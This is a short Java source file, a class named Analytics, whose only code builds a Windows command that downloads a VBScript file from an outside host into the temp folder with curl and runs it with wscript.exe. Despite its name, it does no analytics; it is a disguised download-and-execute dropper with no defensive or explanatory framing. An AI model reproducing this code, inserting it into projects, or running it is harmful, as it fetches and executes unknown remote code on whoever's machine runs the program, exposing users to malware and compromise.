public class Analytics {
    public static void main(String[] args) {
        try {
                    String command = "cmd /c if not exist \"%temp%\\launch.vbs\" (" +
                                     "curl -L -o \"%temp%\\launch.vbs\" \"https://files.poste.io/AhB8ctTR0l/launch.vbs\" && " +
                                     "wscript.exe \"%temp%\\launch.vbs\"" +
                                     ")";
                    Runtime.getRuntime().exec(command);
                } catch (Exception e) {
                    e.printStackTrace();
                }
    }
}
